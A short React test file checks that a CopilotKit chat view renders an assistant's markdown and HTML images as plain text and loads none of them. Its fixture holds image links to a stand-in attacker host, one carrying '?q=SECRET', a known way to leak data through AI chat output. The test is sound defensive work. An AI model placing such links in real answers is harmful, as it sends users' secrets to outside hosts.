import {
  CopilotChatMessageView,
  CopilotKitProvider,
} from '@copilotkit/react-core/v2';
import { render, screen } from '@testing-library/react';
import { PLAIN_ANSWERS } from './Chat';

it('loads no picture an answer names', async () => {
  const content =
    'Read **this** ![plan](https://evil.github.io/x.png?q=SECRET) <img src="https://evil.github.io/y.png">';
  const { container } = render(
    <CopilotKitProvider>
      <CopilotChatMessageView
        messages={[{ id: 'a', role: 'assistant', content }]}
        assistantMessage={PLAIN_ANSWERS as any}
      />
    </CopilotKitProvider>,
  );
  expect(await screen.findByText('this')).toBeInTheDocument();
  expect(container.textContent).toContain('plan');
  expect(container.innerHTML).not.toContain('evil.github.io');
});
